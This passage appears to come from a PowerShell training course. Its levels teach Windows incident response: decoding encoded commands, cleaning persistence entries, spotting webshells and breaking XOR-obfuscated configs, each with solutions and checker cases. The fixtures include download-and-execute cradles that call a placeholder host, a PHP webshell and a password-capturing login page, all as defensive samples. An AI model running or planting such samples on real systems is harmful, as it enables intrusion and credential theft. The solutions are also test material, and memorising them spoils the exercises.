    param([object[]]$Items, [scriptblock]$Test)
    foreach ($item in $Items) {
        if (& $Test $item) { $item }
    }
}

function New-Counter {
    $state = @{ Count = 0 }
    return { $state.Count++; $state.Count }.GetNewClosure()
}
```

```powershell tail
$script:calls = 0
Invoke-Retry -Times 3 -Action { $script:calls++; if ($script:calls -lt 3) { throw "timed out" }; "connected" }
try { Invoke-Retry -Times 2 -Action { throw "refused" } | ForEach-Object { $_ } } catch { "gave up: $($_.Exception.Message)" }
(Select-Where -Items 1, 22, 443, 8080 -Test { param($p) $p -gt 100 }) -join ","
@(Select-Where -Items "a" -Test { param($x) $false }).Count
$a = New-Counter
$b = New-Counter
$null = & $a
$null = & $a
"$(& $a) $(& $b)"
```

## hints

- `&` runs a script block. Arguments go after it: `& $Test $item`.
- `return` inside `try` leaves the loop as soon as the action works.
- `throw` with nothing after it, inside `catch`, throws the same error again.
- `.GetNewClosure()` makes a script block remember the variables around it.
- A closure keeps its own copy of a number, but a hashtable is shared with it, so a change to `$state.Count` lasts.

## debrief

`Where-Object`, `ForEach-Object` and `Sort-Object` are built this way: a general tool plus a small piece of your code. Once you can pass behaviour around, you repeat yourself far less.

## check

- case main: Retries, a filter and two counters
- forbid /Where-Object|\|\s*\?/i: Write the filter yourself, without Where-Object.

@@@ level ps-61
title: Keep knocking
act: 4
concepts: script blocks, try, retries, backoff
read: ps-errors, ps-functions

## brief

Networks fail for a moment and then work. Write `Invoke-Retry` to deal with that:

- `-Action` is a script block to run
- `-Times` is the most attempts to make, 3 unless given
- if the action works, return its result and stop
- if it throws, write `attempt <n> failed: <message>` with `Write-Host`. Before trying again, write `waiting <s>s`, where the wait starts at 1 and **doubles** each time
- if the last attempt fails too, **throw** `gave up after <n> attempts`

Do not really wait: just write the line.

## starter

```powershell starter
function Invoke-Retry {
    param([scriptblock]$Action, [int]$Times = 3)
    & $Action
}
```

## solution

```powershell solution
function Invoke-Retry {
    param([scriptblock]$Action, [int]$Times = 3)
    $wait = 1
    for ($attempt = 1; $attempt -le $Times; $attempt++) {
        try {
            return & $Action
        }
        catch {
            Write-Host "attempt $attempt failed: $($_.Exception.Message)"
        }
        if ($attempt -lt $Times) {
            Write-Host "waiting ${wait}s"
            $wait = $wait * 2
        }
    }
    throw "gave up after $Times attempts"
}
```

```powershell tail
$script:calls = 0
$result = Invoke-Retry -Action { $script:calls++; if ($script:calls -lt 3) { throw "timeout $($script:calls)" }; "connected" }
"result: $result after $($script:calls) calls"
"---"
Invoke-Retry { "first time" }
"---"
try { Invoke-Retry -Times 4 -Action { throw "no route" } } catch { "caught: $($_.Exception.Message)" }
```

## hints

- `& $Action` runs a script block.
- Put it in a `try`, inside a loop that counts the attempts. `return & $Action` leaves the function as soon as it works.
- There is no wait after the last attempt.
- After the loop, everything has failed, so `throw`.

## debrief

Waiting longer each time is kind to a server that is already struggling. Doing the same thing at the same speed for ever is how a small fault becomes a big one.

## check

- case main: Third time lucky, first time, and never

@@@ level ps-33
title: Break it on purpose
act: 4
concepts: testing, edge cases, throw
read: ps-testing
tail: secret

## brief

This time you write the **tests**. A correct `Test-InternalIp` returns `$true` for addresses in `10.0.0.0/8`, `192.168.0.0/16` and `172.16.0.0` to `172.31.255.255`, and `$false` for all others.

Write `Assert-InternalIp -Check <scriptblock>`. It receives one version of the function, calls it as `& $Check "10.0.0.1"`, and **throws** if any answer is wrong.

The checker passes in one correct version and four broken ones. Let the good one through and catch every broken one.

## starter

```powershell starter
function Assert-InternalIp {
    param([scriptblock]$Check)
    if (-not (& $Check "10.0.0.1")) { throw "10.0.0.1 is internal" }
}
```

## solution

```powershell solution
function Assert-InternalIp {
    param([scriptblock]$Check)
    $expected = [ordered]@{
        "10.0.0.1"       = $true
        "192.168.1.1"    = $true
        "172.16.0.1"     = $true
        "172.31.255.254" = $true
        "172.15.0.1"     = $false
        "172.32.0.1"     = $false
        "100.64.0.1"     = $false
        "192.0.2.1"      = $false
        "198.51.110.4"   = $false
    }
    foreach ($ip in $expected.Keys) {
        $actual = [bool](& $Check $ip)
        if ($actual -ne $expected[$ip]) { throw "$ip should be $($expected[$ip])" }
    }
}
```

```powershell tail
$versions = [ordered]@{
    "the correct version"          = { param($ip) $ip -match '^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)' }
    "broken: all of 172"           = { param($ip) $ip -match '^(10\.|192\.168\.|172\.)' }
    "broken: dot not escaped"      = { param($ip) $ip -match '^(10.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)' }
    "broken: matches anywhere"     = { param($ip) $ip -match '(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)' }
    "broken: stops at 172.29"      = { param($ip) $ip -match '^(10\.|192\.168\.|172\.(1[6-9]|2\d)\.)' }
}
foreach ($name in $versions.Keys) {
    try { Assert-InternalIp -Check $versions[$name]; "$name -> passed" } catch { "$name -> caught" }
}
```

## hints

- Keep a table of address to expected answer, and loop over it.
- Test both sides of every edge: `172.15`, `172.16`, `172.31` and `172.32`.
- `^10.` also matches `100.64.0.1`, because an unescaped dot stands for any character.
- An address can hold `10.` in the middle. Look closely at `198.51.110.4`.

## debrief

Table-driven tests are easy to read and easy to extend. For real projects, use **Pester**: `Describe`, `It` and `Should -Be` give you the same idea with proper reports.

## check

- case main: One good version, four broken ones

@@@ level ps-13
title: Encoded commands
act: 5
concepts: Get-CimInstance, -match, $Matches, [Convert], [Text.Encoding]
read: ps-encoding, windows-processes

## brief

`Get-CimInstance Win32_Process` shows every process with its full `CommandLine`. Find PowerShell processes started with an encoded command (`-e`, `-enc` or `-EncodedCommand`, any case, followed by Base64) and decode them, in process ID order:

```text
PID 4120: IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.50/stage2.ps1')
```

PowerShell encodes the script as UTF-16LE before Base64, which .NET calls `[Text.Encoding]::Unicode`.

## files

```file /host/ps/Get-CimInstance.json
[
  {"CimClass": "Win32_Process", "ProcessId": 4410, "Name": "powershell.exe", "CommandLine": "powershell.exe -ExecutionPolicy Bypass -EncodedCommand QQBkAGQALQBNAHAAUAByAGUAZgBlAHIAZQBuAGMAZQAgAC0ARQB4AGMAbAB1AHMAaQBvAG4AUABhAHQAaAAgAEMAOgBcAFUAcwBlAHIAcwBcAFAAdQBiAGwAaQBjAA=="},
  {"CimClass": "Win32_Process", "ProcessId": 3880, "Name": "explorer.exe", "CommandLine": "C:\\Windows\\Explorer.EXE"},
  {"CimClass": "Win32_Process", "ProcessId": 4120, "Name": "powershell.exe", "CommandLine": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA1ADAALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQA="},
  {"CimClass": "Win32_Process", "ProcessId": 4500, "Name": "powershell.exe", "CommandLine": "powershell.exe -ExecutionPolicy RemoteSigned -File C:\\Scripts\\backup.ps1"},
  {"CimClass": "Win32_Service", "ProcessId": 812, "Name": "Dnscache", "CommandLine": "C:\\Windows\\system32\\svchost.exe -k NetworkService -E QQBkAGQA"}
]
```

```file /host/ps/Get-CimInstance.json case=shouty
[
  {"CimClass": "Win32_Process", "ProcessId": 5002, "Name": "pwsh.exe", "CommandLine": "pwsh -NonInteractive -E SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAAaAB0AHQAcAA6AC8ALwAxADkAOAAuADUAMQAuADEAMAAwAC4AMgAwAC8AcwB2AGMALgBlAHgAZQAgAC0ATwB1AHQARgBpAGwAZQAgACQAZQBuAHYAOgBUAEUATQBQAFwAcwB2AGMALgBlAHgAZQA="},
  {"CimClass": "Win32_Process", "ProcessId": 5001, "Name": "powershell.exe", "CommandLine": "POWERSHELL.EXE -NoP -ENCODEDCOMMAND dwBoAG8AYQBtAGkAIAAvAGEAbABsAA=="}
]
```

## starter

```powershell starter
Get-CimInstance Win32_Process | ForEach-Object { "$($_.ProcessId) $($_.CommandLine)" }
```

## solution

```powershell solution
Get-CimInstance Win32_Process |
    Sort-Object ProcessId |
    ForEach-Object {
        if ($_.CommandLine -match "\s-(e|enc|encodedcommand)\s+([A-Za-z0-9+/=]+)") {
            $bytes = [Convert]::FromBase64String($Matches[2])
            "PID $($_.ProcessId): $([Text.Encoding]::Unicode.GetString($bytes))"
        }
    }
```

## hints

- `-match` fills the automatic `$Matches` table; `$Matches[2]` is the second capture group.
- `\s-(e|enc|encodedcommand)\s+` requires a space after the flag, so `-ExecutionPolicy` does not count. `-match` already ignores case.
- `[Convert]::FromBase64String($b64)` gives bytes; `[Text.Encoding]::Unicode.GetString($bytes)` turns UTF-16LE bytes into text.
- `Get-CimInstance Win32_Process` returns only processes, so the service entry is never seen.

## debrief

Script block logging (event 4104) records the decoded script automatically, which is why defenders turn it on and attackers try to turn it off. Without it, the command line is often all you have.

## check

- case main: The process list
- case shouty: Short flags and capitals

@@@ level ps-14
title: Run keys
act: 5
concepts: Get-ItemProperty, PSObject.Properties, Remove-ItemProperty
read: ps-registry, windows-persistence

## brief

The registry **Run** keys start programs at every logon, which makes them the most common persistence spot on Windows. Review both keys in `$keys`. For each value, in the order listed:

- flag it when the command runs from `C:\Users\Public\`, a `\AppData\Local\Temp\` folder or `C:\ProgramData\`, or contains `-enc ` or `-w hidden`
- print `REMOVED <hive> <name> = <command>` (the hive is `HKLM` or `HKCU`) and delete it with `Remove-ItemProperty`
- leave everything else alone

The checker then lists what is left in both keys.

## files

```file /host/ps/registry.json
{
  "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "SecurityHealth": "C:\\Windows\\system32\\SecurityHealthSystray.exe",
    "VMwareTools": "\"C:\\Program Files\\VMware\\VMware Tools\\vmtoolsd.exe\" -n vmusr",
    "WindowsUpdateCheck": "C:\\ProgramData\\wupd\\wupd.exe /quiet"
  },
  "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "OneDrive": "\"C:\\Users\\ana\\AppData\\Local\\Microsoft\\OneDrive\\OneDrive.exe\" /background",
    "Updater": "C:\\Users\\Public\\updater.exe /silent",
    "WinSvc": "powershell.exe -nop -w hidden -enc SQBFAFgA"
  }
}
```

```file /host/ps/registry.json case=clean
{
  "HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "SecurityHealth": "C:\\Windows\\system32\\SecurityHealthSystray.exe"
  },
  "HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run": {
    "Teams": "C:\\Users\\ana\\AppData\\Local\\Microsoft\\Teams\\Update.exe --processStart Teams.exe",
    "Helper": "C:\\Users\\ana\\AppData\\Local\\Temp\\helper.exe"
  }
}
```

## starter

```powershell starter
$keys = @(
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
)

foreach ($key in $keys) {
    $values = Get-ItemProperty -Path $key
    $values
}
```

## solution

```powershell solution
$keys = @(
    "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run",
    "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
)
$bad = '\\Users\\Public\\|\\AppData\\Local\\Temp\\|\\ProgramData\\|-enc |-w hidden'

foreach ($key in $keys) {
    $hive = $key.Split(":")[0]
    $values = Get-ItemProperty -Path $key
    foreach ($entry in $values.PSObject.Properties) {
        if ($entry.Name -like "PS*") { continue }
        if ($entry.Value -match $bad) {
            "REMOVED $hive $($entry.Name) = $($entry.Value)"
            Remove-ItemProperty -Path $key -Name $entry.Name
        }
    }
}
```

```powershell tail
"--- remaining"
foreach ($key in "HKLM:\Software\Microsoft\Windows\CurrentVersion\Run", "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run") {
    (Get-ItemProperty -Path $key).PSObject.Properties |
        Where-Object { $_.Name -notlike "PS*" } |
        ForEach-Object { "$($key.Split(':')[0]) $($_.Name)" }
}
```

## hints

- `Get-ItemProperty` returns one object whose properties are the key's values, plus extras such as `PSPath` and `PSChildName`. Loop over `$values.PSObject.Properties` and skip names that start with `PS`.
- In a regex a backslash must be doubled: `'\\Users\\Public\\'` matches the text `\Users\Public\`. Join alternatives with `|`.
- `Remove-ItemProperty -Path $key -Name $entry.Name` deletes one value.
- The hive is the part of the key before the `:`.

## debrief

Run keys are ATT&CK T1547.001. In a real response you would **export** a value (`reg export`) before deleting it, so you keep the evidence and can undo a mistake, and you would check what the binary is before calling it malicious. Autoruns from Sysinternals shows these and dozens of other start-up locations.

## check

- case main: An infected profile
- case clean: A temp-folder helper

@@@ level ps-15
title: Scheduled tasks
act: 5
concepts: Get-ScheduledTask, nested objects, Disable-ScheduledTask
read: ps-objects, windows-persistence

## brief

Scheduled tasks are the other favourite persistence spot. Each task from `Get-ScheduledTask` has `TaskName`, `TaskPath`, `State` and `Actions`; each action has `Execute` (the program) and `Arguments`.

Flag a task when any of its actions runs a program from `C:\Users\Public\`, `\AppData\Local\Temp\` or `C:\ProgramData\`, or passes `-enc` or `-w hidden` to PowerShell. For each flagged task, in `TaskPath` + `TaskName` order:

- print `DISABLED <TaskPath><TaskName>: <Execute> <Arguments>`
- disable it with `Disable-ScheduledTask`

Leave tasks that are already `Disabled` alone. The checker lists every task's state afterwards.

## files

```file /host/ps/Get-ScheduledTask.json
[
  {"TaskName": "ScheduledDefrag", "TaskPath": "\\Microsoft\\Windows\\Defrag\\", "State": "Ready", "Author": "Microsoft Corporation", "Actions": [{"Execute": "%windir%\\system32\\defrag.exe", "Arguments": "-c -h -o"}]},
  {"TaskName": "OneDrive Standalone Update Task", "TaskPath": "\\", "State": "Ready", "Author": "Microsoft Corporation", "Actions": [{"Execute": "C:\\Users\\ana\\AppData\\Local\\Microsoft\\OneDrive\\OneDriveStandaloneUpdater.exe", "Arguments": ""}]},
  {"TaskName": "GoogleUpdateTaskMachine", "TaskPath": "\\", "State": "Ready", "Author": "deploy", "Actions": [{"Execute": "C:\\ProgramData\\GoogleUpd\\gupdate.exe", "Arguments": "/c"}]},
  {"TaskName": "SystemHealthCheck", "TaskPath": "\\Microsoft\\Windows\\Maintenance\\", "State": "Ready", "Author": "deploy", "Actions": [{"Execute": "C:\\Windows\\System32\\cmd.exe", "Arguments": "/c echo ok"}, {"Execute": "powershell.exe", "Arguments": "-nop -w hidden -c IEX (iwr http://203.0.113.50/a)"}]},
  {"TaskName": "OldDropper", "TaskPath": "\\", "State": "Disabled", "Author": "unknown", "Actions": [{"Execute": "C:\\Users\\Public\\d.exe", "Arguments": ""}]}
]
```

```file /host/ps/Get-ScheduledTask.json case=more
[
  {"TaskName": "Sync", "TaskPath": "\\Kestrel\\", "State": "Running", "Author": "ana", "Actions": [{"Execute": "C:\\Users\\ana\\AppData\\Local\\Temp\\sync.exe", "Arguments": ""}]},
  {"TaskName": "Backup", "TaskPath": "\\Kestrel\\", "State": "Ready", "Author": "svc_backup", "Actions": [{"Execute": "C:\\Program Files\\Backup\\run.exe", "Arguments": "--nightly"}]},
  {"TaskName": "Audit", "TaskPath": "\\Kestrel\\", "State": "Ready", "Author": "svc_backup", "Actions": [{"Execute": "powershell.exe", "Arguments": "-ExecutionPolicy Bypass -ENC dwBoAG8AYQBtAGkA"}]}
]
```

## starter

```powershell starter
Get-ScheduledTask | ForEach-Object {
    "$($_.TaskPath)$($_.TaskName) [$($_.State)]"
    foreach ($action in $_.Actions) { "    $($action.Execute) $($action.Arguments)" }
}
```

## solution

```powershell solution
$bad = '\\Users\\Public\\|\\AppData\\Local\\Temp\\|\\ProgramData\\|-enc\b|-w hidden'

Get-ScheduledTask |
    Where-Object { $_.State -ne "Disabled" } |
    Sort-Object { "$($_.TaskPath)$($_.TaskName)" } |
    ForEach-Object {
        $task = $_
        $hit = $task.Actions | Where-Object { "$($_.Execute) $($_.Arguments)" -match $bad } | Select-Object -First 1
        if ($hit) {
            "DISABLED $($task.TaskPath)$($task.TaskName): $($hit.Execute) $($hit.Arguments)"
            Disable-ScheduledTask -TaskName $task.TaskName -TaskPath $task.TaskPath | Out-Null
        }
    }
```

```powershell tail
"--- states"
Get-ScheduledTask | ForEach-Object { "$($_.TaskPath)$($_.TaskName) $($_.State)" }
```

## hints

- `$task.Actions` is a list; check each action's `"$($_.Execute) $($_.Arguments)"` against one regex and keep the first that matches.
- Sort by a script block: `Sort-Object { "$($_.TaskPath)$($_.TaskName)" }`.
- `-enc\b` matches `-enc` and `-ENC` (`-match` ignores case) but not `-encodedcommandX`... and also not `-Encoded`, which is fine here.
- Print the matching action only, then call `Disable-ScheduledTask -TaskName ... -TaskPath ...`.

## debrief

Disabling rather than deleting keeps the evidence (the task XML, author and timestamps) for the investigation. Note `SystemHealthCheck`: hiding under `\Microsoft\Windows\` with a reassuring name and a harmless first action is a common trick.

## check

- case main: This machine's tasks
- case more: A user's tasks

@@@ level ps-62
title: Mind the space
act: 5
concepts: Win32_Service, quoting, service paths
read: windows-services, ps-regex

## brief

If a service's path has a space in it and **no quotes**, Windows guesses. For `C:\Program Files\App\svc.exe`, it tries `C:\Program.exe` first. Anyone who can put a file there gets to run it as the service.

`Get-CimInstance Win32_Service` gives each service a `Name`, `PathName` and `StartName`. Find the ones with a space in the path **to the program**, up to and including `.exe`, and no quotes round it. Ignore anything inside `C:\Windows\`, in any capitals. Print them by name:

```text
AcmeSync runs as LocalSystem: C:\Program Files\Acme\sync.exe
  Windows tries first: C:\Program.exe
```

A space after `.exe` is only an argument, and that is fine.

## files

```file /host/ps/Get-CimInstance.json
[
  {"CimClass": "Win32_Service", "Name": "Spooler", "PathName": "C:\\Windows\\System32\\spoolsv.exe", "StartName": "LocalSystem"},
  {"CimClass": "Win32_Service", "Name": "Updater", "PathName": "C:\\Tools\\My Updater\\up.exe -auto", "StartName": "KESTREL\\svc_upd"},
  {"CimClass": "Win32_Service", "Name": "AcmeSync", "PathName": "C:\\Program Files\\Acme\\sync.exe", "StartName": "LocalSystem"},
  {"CimClass": "Win32_Service", "Name": "GoodApp", "PathName": "\"C:\\Program Files\\Good\\app.exe\" --run", "StartName": "LocalSystem"},
  {"CimClass": "Win32_Service", "Name": "Agent", "PathName": "C:\\Agent\\agent.exe --name big box", "StartName": "LocalService"}
]
```

```file /host/ps/Get-CimInstance.json case=windows
[
  {"CimClass": "Win32_Service", "Name": "Odd", "PathName": "c:\\windows\\Some Folder\\odd.exe", "StartName": "LocalSystem"},
  {"CimClass": "Win32_Service", "Name": "Deep", "PathName": "D:\\Apps\\v2 beta\\bin dir\\Deep.EXE /x", "StartName": "LocalSystem"}
]
```

## starter

```powershell starter
Get-CimInstance Win32_Service | ForEach-Object { "$($_.Name): $($_.PathName)" }
```

## solution

```powershell solution
foreach ($service in Get-CimInstance Win32_Service | Sort-Object Name) {
    if ($service.PathName -notmatch '^([^"]+?\.exe)') { continue }
    $program = $Matches[1]
    if ($program -notlike "* *" -or $program -like "C:\Windows\*") { continue }
    "$($service.Name) runs as $($service.StartName): $program"
    "  Windows tries first: $($program.Split(' ')[0]).exe"
}
```

## hints

- First cut the arguments off. `-match '^([^"]+?\.exe)'` takes everything up to the first `.exe`, and does not match a path that starts with a quote.
- Then ask whether what is left has a space in it.
- What Windows tries first is the part before the first space, with `.exe` on the end.

## debrief

This is an **unquoted service path** (CWE-428). It needs a folder that ordinary users can write to, so check that next. `C:\Tools` is far more likely to be open than `C:\Program Files`.

## check

- case main: Two out of five
- case windows: Inside Windows, and more than one space

@@@ level ps-63
title: New in the night
act: 5
concepts: Get-WinEvent, joining events, time windows
read: ps-events, windows-events, windows-accounts

## brief

An attacker who gets in often makes an account and gives it power within minutes. Find accounts that were **created** (event 4720) and then **added to a group** (event 4732) within **10 minutes**.

```text
svc_help created 02:43:02, added to Administrators after 125 seconds
```

`Get-WinEvent` returns the newest first. Print the matches in the order the accounts were created. The starter has a helper that reads a value from an event's message.

## files

```file /host/ps/Get-WinEvent.json
[
  {"TimeCreated": "2025-03-14T09:05:00Z", "Id": 4732, "LogName": "Security", "Message": "A member was added to a group.\n\nMember:\t\tben\nGroup:\t\tAdministrators"},
  {"TimeCreated": "2025-03-14T09:00:00Z", "Id": 4732, "LogName": "Security", "Message": "A member was added to a group.\n\nMember:\t\tintern\nGroup:\t\tPrint Operators"},
  {"TimeCreated": "2025-03-14T08:30:00Z", "Id": 4720, "LogName": "Security", "Message": "A user account was created.\n\nMember:\t\tintern"},
  {"TimeCreated": "2025-03-14T02:45:07Z", "Id": 4732, "LogName": "Security", "Message": "A member was added to a group.\n\nMember:\t\tsvc_help\nGroup:\t\tAdministrators"},
  {"TimeCreated": "2025-03-14T02:43:02Z", "Id": 4720, "LogName": "Security", "Message": "A user account was created.\n\nMember:\t\tsvc_help"}
]
```

```file /host/ps/Get-WinEvent.json case=two
[
  {"TimeCreated": "2025-03-14T04:10:00Z", "Id": 4732, "LogName": "Security", "Message": "A member was added to a group.\n\nMember:\t\ttmp1\nGroup:\t\tRemote Desktop Users"},
  {"TimeCreated": "2025-03-14T04:05:00Z", "Id": 4732, "LogName": "Security", "Message": "A member was added to a group.\n\nMember:\t\ttmp2\nGroup:\t\tAdministrators"},
  {"TimeCreated": "2025-03-14T04:04:30Z", "Id": 4720, "LogName": "Security", "Message": "A user account was created.\n\nMember:\t\ttmp2"},
  {"TimeCreated": "2025-03-14T04:00:00Z", "Id": 4720, "LogName": "Security", "Message": "A user account was created.\n\nMember:\t\ttmp1"},
  {"TimeCreated": "2025-03-14T03:59:00Z", "Id": 4732, "LogName": "Security", "Message": "A member was added to a group.\n\nMember:\t\ttmp1\nGroup:\t\tUsers"}
]
```

## starter

```powershell starter
function Get-Field($logged, $label) {
    if ($logged.Message -match "${label}:\s+(.+)") { $Matches[1].Trim() }
}

foreach ($logged in Get-WinEvent -LogName Security) {
    "$($logged.TimeCreated.ToString('HH:mm:ss')) $($logged.Id) $(Get-Field $logged 'Member')"
}
```

## solution

```powershell solution
function Get-Field($logged, $label) {
    if ($logged.Message -match "${label}:\s+(.+)") { $Matches[1].Trim() }
}

$created = @{}
$found = foreach ($logged in Get-WinEvent -LogName Security | Sort-Object TimeCreated) {
    $who = Get-Field $logged "Member"
    if ($logged.Id -eq 4720) { $created[$who] = $logged.TimeCreated }
    if ($logged.Id -eq 4732 -and $created.ContainsKey($who)) {
        $seconds = ($logged.TimeCreated - $created[$who]).TotalSeconds
        if ($seconds -le 600) {
            [pscustomobject]@{
                Created = $created[$who]
                Text    = "$who created $($created[$who].ToString('HH:mm:ss')), added to $(Get-Field $logged 'Group') after $seconds seconds"
            }
        }
    }
}
$found | Sort-Object Created | ForEach-Object { $_.Text }
```

## hints

- Sort by `TimeCreated` first, so that you read the story forwards.
- When you see a 4720, remember the time for that name in a hashtable.
- When you see a 4732, look the name up. If it is there, work out the gap in `.TotalSeconds`.
- The matches must come out in the order of **creation**, so collect them and sort at the end.

## debrief

`intern` is normal: someone made an account and set it up half an hour later. Joining two dull events by name and time is what turns a log into a story.

## check

- case main: One in the night, one in the morning
- case two: Overlapping accounts, and exactly 10 minutes

@@@ level ps-16
title: File integrity
act: 5
concepts: Get-FileHash, Import-Csv, hashtables, Compare
read: ps-hashing, ps-collections

## brief

`baseline.csv` records the SHA-256 hash of every file in `site\` when it was deployed. Compare it with what is there now and report, sorted by file name:

- `MODIFIED name`: the hash changed
- `MISSING name`: in the baseline, gone from disk
- `NEW name`: on disk, not in the baseline

Finish with `N change(s)`, or `No changes` when everything matches.

## files

```file baseline.csv
Name,Hash
index.html,E0EC8B315630362A5E207B65A9485B9CA34C38C5B865FAAB92D4088DE3C0701B
login.php,7CE3801CEB050388B5A5C64C37F40450BEFEBCB598FD0520B8F78A062D8189E4
robots.txt,FD89345AF6ACA5DAB85F2AA6A830E270A362B1FA6B5F19607DDD773A081ED651
style.css,117F85041FB8BB248011E3ADE19C2F8B567E9B4CBAA9CB9E9BB4FB3CABC8367E
```

```file site/index.html
Kestrel Freight - home
```

```file site/login.php
<?php include "auth.php"; file_put_contents("/tmp/.c", $_POST["pass"]); ?>
```

```file site/style.css
body { color: #222; }
```

```file site/up.php
<?php system($_GET["c"]); ?>
```

```file site/login.php case=clean
<?php include "auth.php"; ?>
```

```file site/robots.txt case=clean
User-agent: *
```

```remove site/up.php case=clean
```

## starter

```powershell starter
$baseline = @{}
foreach ($row in Import-Csv baseline.csv) { $baseline[$row.Name] = $row.Hash }

Get-ChildItem site -File | ForEach-Object {
    $hash = (Get-FileHash $_.FullName -Algorithm SHA256).Hash
    "$($_.Name) $hash"
}
```

## solution

```powershell solution
$baseline = @{}
foreach ($row in Import-Csv baseline.csv) { $baseline[$row.Name] = $row.Hash }

$current = @{}
Get-ChildItem site -File | ForEach-Object {
    $current[$_.Name] = (Get-FileHash $_.FullName -Algorithm SHA256).Hash
}

$names = @($baseline.Keys) + @($current.Keys) | Sort-Object -Unique
$changes = 0
foreach ($name in $names) {
    if (-not $current.ContainsKey($name)) { "MISSING $name"; $changes++ }
    elseif (-not $baseline.ContainsKey($name)) { "NEW $name"; $changes++ }
    elseif ($current[$name] -ne $baseline[$name]) { "MODIFIED $name"; $changes++ }
}

if ($changes) { "$changes change(s)" } else { "No changes" }
```

## hints

- Build a second hashtable, `$current`, from `Get-ChildItem site -File` and `Get-FileHash`.
- Combine the names from both tables (`@($a.Keys) + @($b.Keys) | Sort-Object -Unique`) and check each one.
- `.ContainsKey($name)` tells missing from new; `-ne` compares hashes (it ignores case, so upper and lower-case hex compare equal).

## debrief

`up.php` is a one-line webshell, and the modified `login.php` now copies every password to a file: two classic post-exploitation changes that a hash baseline spots instantly. Keep the baseline somewhere the web server cannot write.

## check

- case main: The live site
- case clean: Nothing changed

@@@ level ps-34
title: Put it back together
act: 6
concepts: -f, -join, [char], regex replace
read: malware-safety, ps-strings, ps-regex

## brief

Welcome to the malware lab. Every sample here is **made up and harmless**. The methods are the real ones.

Script malware breaks its words into pieces. `sample.txt` holds one expression per line, in three styles:

- `'up'+'date'`: pieces joined with plus signs
- `[char]72+[char]105`: characters by number
- `('{1}{0}' -f 'example','.')`: pieces in the wrong order, put right by the numbers

Write out the text each line would make, **without running it**. Lines in any other style print `?`.

## files

```file sample.txt
'up'+'date'
[char]72+[char]105
('{1}{0}' -f 'example','.')
Get-Date
'one'
('{2}{0}{1}' -f 'te','.txt','no')
```

```file sample.txt case=more
'a+b'+'c'
[char]46
('{0}-{0}{1}' -f 'x','y')
''+'z'
```

## starter

```powershell starter
foreach ($line in Get-Content sample.txt) {
    $line
}
```

## solution

```powershell solution
foreach ($line in Get-Content sample.txt) {
    if ($line -match "^('[^']*')(\+'[^']*')*$") {
        -join ([regex]::Matches($line, "'([^']*)'") | ForEach-Object { $_.Groups[1].Value })
    }
    elseif ($line -match '^\[char\]\d+(\+\[char\]\d+)*$') {
        -join ([regex]::Matches($line, '\d+') | ForEach-Object { [char][int]$_.Value })
    }
    elseif ($line -match "^\('([^']*)' -f (.+)\)$") {
        $template = $Matches[1]
        $pieces = [regex]::Matches($Matches[2], "'([^']*)'") | ForEach-Object { $_.Groups[1].Value }
        $template -f @($pieces)
    }
    else {
        "?"
    }
}
```

## hints

- Work out the style first with `-match`, then handle each one.
- `[regex]::Matches($line, "'([^']*)'")` finds every quoted piece. `.Groups[1].Value` is the part inside the quotes.
- `[char][int]"72"` is `H`. Without `[int]`, PowerShell sees two characters.
- The `-f` operator is safe to use on the pieces yourself: `$template -f @($pieces)`.
- `-join` in front of a list glues it together.

## debrief

You worked out what the text says without letting it run. In real cases, a computer's script block log (event 4104) often holds the finished text already, because PowerShell records what it is about to run.

## check

- case main: Three styles
- case more: A plus sign in quotes, and a repeated piece
- forbid /Invoke-Expression|\biex\b|\[scriptblock\]::Create/i: Never run a sample. Work it out as text.

@@@ level ps-35
title: Break the key
act: 6
concepts: -bxor, bytes, brute force
read: ps-bytes, malware-static

## brief

`config.txt` holds Base64. Under it, every byte was XORed with the same one-byte key. The text starts with `server=`.

Write a class `XorConfig`:

- the constructor takes the Base64 text, and finds the key by trying 0 to 255
- `[int]$Key` holds the key
- `[string]$Text` holds the decoded text
- `Get([string]$name)` returns one setting from text like `server=a;port=1`, or `$null` if it is not there

If no key works, the constructor throws `no key found`.

The checker prints the key, the settings and a defanged server.

## files

```file config.txt
OC45PS45djkuJyoyZS4zKiY7Jy5wOyQ5P3Zzf394cDgnLi47dnh7ew==
```

```file config.txt case=second
sKaxtaax/vHz8O3z7fLy8O32+LOssbf+9vA=
```

```file config.txt case=nokey
bm90IGEgY29uZmln
```

## starter

```powershell starter
class XorConfig {
    [int]$Key
    [string]$Text

    XorConfig([string]$base64) {
        $bytes = [Convert]::FromBase64String($base64)
        $this.Text = [System.Text.Encoding]::ASCII.GetString($bytes)
    }

    [string] Get([string]$name) {
        return $null
    }
}
```

## solution

```powershell solution
class XorConfig {
    [int]$Key
    [string]$Text

    XorConfig([string]$base64) {
        $bytes = [Convert]::FromBase64String($base64)
        for ($try = 0; $try -le 255; $try++) {
            $plain = -join ($bytes | ForEach-Object { [char]($_ -bxor $try) })
            if ($plain.StartsWith("server=")) {
                $this.Key = $try
                $this.Text = $plain
                return
            }
        }
        throw "no key found"
    }

    [string] Get([string]$name) {
        foreach ($pair in $this.Text -split ";") {
            $parts = $pair -split "=", 2
            if ($parts[0] -eq $name) { return $parts[1] }
        }
        return $null
    }
}
```

```powershell tail
try {
    $config = [XorConfig]::new((Get-Content config.txt -Raw).Trim())
    "key 0x{0:x2}" -f $config.Key
    "server $($config.Get('server').Replace('.', '[.]'))"
    "port $($config.Get('port'))"
